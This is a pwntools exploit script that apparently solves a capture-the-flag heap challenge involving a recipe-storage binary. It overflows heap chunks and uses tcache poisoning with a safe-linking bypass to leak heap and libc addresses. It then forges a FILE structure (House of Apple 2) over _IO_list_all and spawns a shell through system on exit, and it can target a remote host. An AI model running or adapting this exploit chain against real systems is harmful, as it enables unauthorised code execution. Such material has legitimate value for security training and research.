#!/usr/bin/env python3
from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py              run against ./chall_patched
# python3 solve.py HOST PORT    run against a remote copy

context.binary = exe = ELF("./chall_patched", checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

class Chall:
    def __init__(self, p):
        self.p=p; self.inrec=False
    def _rec(self):
        if not self.inrec:
            self.p.sendlineafter(b"main> ", b"1"); self.inrec=True
    def store(self, name=b"A", profile=b"B", pressure=1, temp=1):
        self._rec()
        self.p.sendlineafter(b"recipe> ", b"1")
        self.p.sendafter(b"Recipe name: ", name+(b"" if len(name)>=0x1f else b"\n"))
        self.p.sendafter(b"Blend profile: ", profile+(b"" if len(profile)>=0x4f else b"\n"))
        self.p.sendafter(b"Pressure (1-15 bar): ", str(pressure).encode()+b"\n")
        self.p.sendafter(b"Temperature (C): ", str(temp).encode()+b"\n")
        self.p.recvuntil(b"Stored in slot ")
        return int(self.p.recvuntil(b".",drop=True))
    def view(self, slot):
        self._rec()
        self.p.sendlineafter(b"recipe> ", b"3")
        self.p.sendafter(b"Slot: ", str(slot).encode()+b"\n")
        self.p.recvuntil(b"  Name:     ")
        name=self.p.recvuntil(b"\n  Profile:  ",drop=True)   # a leaked byte may be 0x0a
        prof=self.p.recvn(0x50)
        return name,prof
    def clear(self, slot):
        self._rec()
        self.p.sendlineafter(b"recipe> ", b"5")
        self.p.sendafter(b"Slot: ", str(slot).encode()+b"\n")
    def roast(self, slot, data):
        self._rec()
        self.p.sendlineafter(b"recipe> ", b"2")
        self.p.sendafter(b"Slot: ", str(slot).encode()+b"\n")
        self.p.sendafter(b"> ", b"2")
        assert len(data)<=0x68, hex(len(data))
        self.p.sendafter(b"Roast data: ", data)
    def disconnect(self):
        self.p.sendlineafter(b"recipe> ", b"6")
        self.p.sendlineafter(b"main> ", b"4")

def main():
    p=conn(); c=Chall(p)

    # ---- allocate a working set of 0x80 chunks (slots 0..12) ----
    # Only 24 slots exist; keep the initial set minimal. We need ch0 (overflow
    # source for the 0x480), ch1..ch9 (the 0x480 span), ch10 (overflow source for
    # the libc poison) and ch11,ch12 (freed into tcache for that poison).
    NINIT = 13
    for i in range(NINIT):
        c.store(name=b"nm%02d"%i, profile=b"pf%02d"%i)

    # ---- overflow slot0 -> slot1.size = 0x481 (spans slots 1..9) ----
    c.roast(0, b"A"*0x50 + p64(0) + p64(0x481) + p64(0))
    c.clear(1)                       # slot1 -> unsorted bin (0x480)

    # carve twice from the unsorted chunk (contiguous). a=chunk1, b=chunk2 loc.
    a = c.store(name=b"AA", profile=b"\n")   # takes chunk1; remainder at chunk2
    b = c.store(name=b"BB", profile=b"\n")   # takes chunk2; remainder R at chunk3

    # ---- heap leak: b aliases slot2; free slot2 -> tcache, read fd via b ----
    c.clear(2)                       # frees chunk2 (==b) into tcache[0x80] (count1)
    nameb, profb = c.view(b)
    assert len(nameb) == 5, "a zero byte cut the %s leak short, run again"
    heap = u64(nameb.ljust(8, b"\x00")) << 12
    log.success("heap = %#x", heap)

    # chunk header addr of the i-th 0x80 chunk (slot i as originally allocated)
    ch  = lambda i: heap + 0x290 + i*0x80      # header
    mem = lambda i: heap + 0x2a0 + i*0x80      # user mem

    # drain chunk2 out of tcache[0x80] so the count returns to 0 (head becomes an
    # unused garbage value that is never accessed again while count==0).
    c.store(name=b"drn0", profile=b"\n")       # pops chunk2 -> tcache[0x80] empty

    # ---- libc leak: poison tcache[0x80] using chunk10 overflow -> chunk11,
    #      allocate a viewer whose profile dump [mem+0x20, +0x70) covers R.fd ----
    c.clear(12)                                # tcache[0x80]: head=chunk12
    c.clear(11)                                # tcache[0x80]: head=chunk11 -> chunk12
    viewer_mem = ch(3) - 0x20
    # profile dump = [viewer_mem+0x20, +0x70) = [ch(3), ch(3)+0x50): R.fd at off 0x10
    poison = ((mem(11)) >> 12) ^ viewer_mem
    # overflow chunk10 -> set chunk11.size=0x81, chunk11.fd = poison
    c.roast(10, b"\x00"*0x58 + p64(0x81) + p64(poison))
    c.store(name=b"junk")                      # pops chunk11, head=viewer
    vslot = c.store(name=b"\n", profile=b"\n") # pops viewer_mem -> tcache[0x80] empty
    _, vprof = c.view(vslot)
    libc.address = u64(vprof[0x10:0x18]) - 0x203b20    # main_arena+96
    log.success("libc = %#x", libc.address)
    assert (libc.address & 0xfff) == 0, "libc leak failed"

    # tcache[0x80] is now empty (count 0); subsequent 0x80 allocs come from the
    # unsorted remainder R (contiguous, predictable).

    # ===================== House of Apple 2 =====================
    # Contiguous 0x80 chunks are now carved from R starting at ch(3)=heap+0x410.
    F  = ch(3) + 0x10          # first file chunk mem = heap+0x420
    W  = F + 0x100
    WV = F + 0x200
    region = bytearray(0x340)
    def put(off, val):
        if isinstance(val, int): val = p64(val)
        region[off:off+len(val)] = val
    put(0x00, b"  sh".ljust(8, b"\x00"))       # _flags  (rdi to system)
    put(0x20, 0)                               # _IO_write_base
    put(0x28, 1)                               # _IO_write_ptr > base -> OVERFLOW
    put(0x88, F + 0x08)                         # _lock -> points at zero qword
    put(0xa0, W)                                # _wide_data
    put(0xd8, libc.sym._IO_wfile_jumps)         # vtable
    put(0x100 + 0x30, 0)                        # W->_IO_buf_base = 0
    put(0x100 + 0xe0, WV)                       # W->_wide_vtable
    put(0x200 + 0x68, libc.sym.system)          # WV->__doallocate = system

    NFILE = 6
    fslots = []
    for k in range(NFILE):                      # allocate contiguous file chunks
        fslots.append(c.store(name=bytes(region[k*0x80 : k*0x80+0x1f]), profile=b"\n"))
    c.store(name=b"GUARD", profile=b"\n")       # overflow sink for last roast
    for k in range(NFILE):                      # write file bodies via overflow
        c.roast(fslots[k], bytes(region[k*0x80+0x20 : k*0x80+0x88]))

    # ---- tcache poison -> allocate a chunk over _IO_list_all, write &F ----
    # R (unsorted remainder ch3..ch9) is now exhausted by 6 file + 1 guard.
    # g,h,i come contiguously from the TOP chunk at ch(NINIT) (top was untouched).
    g = c.store(name=b"G", profile=b"\n")       # ch(NINIT)   predecessor (ovf src)
    h = c.store(name=b"H", profile=b"\n")       # ch(NINIT+1) -> tcache head
    i = c.store(name=b"I", profile=b"\n")       # ch(NINIT+2)
    h_mem = ch(NINIT+1) + 0x10
    c.clear(i); c.clear(h)                       # tcache[0x80]: head=h -> i
    poison2 = (h_mem >> 12) ^ libc.sym._IO_list_all
    c.roast(g, b"\x00"*0x58 + p64(0x81) + p64(poison2))   # h.fd -> _IO_list_all
    c.store(name=b"junk2", profile=b"\n")        # pops h
    c.store(name=p64(F), profile=b"\n")          # pops _IO_list_all -> writes &F
    log.info("wrote &F to _IO_list_all")

    # ---- trigger: exit -> _IO_flush_all -> system("  sh") ----
    c.disconnect()
    p.interactive()

if __name__=="__main__":
    main()
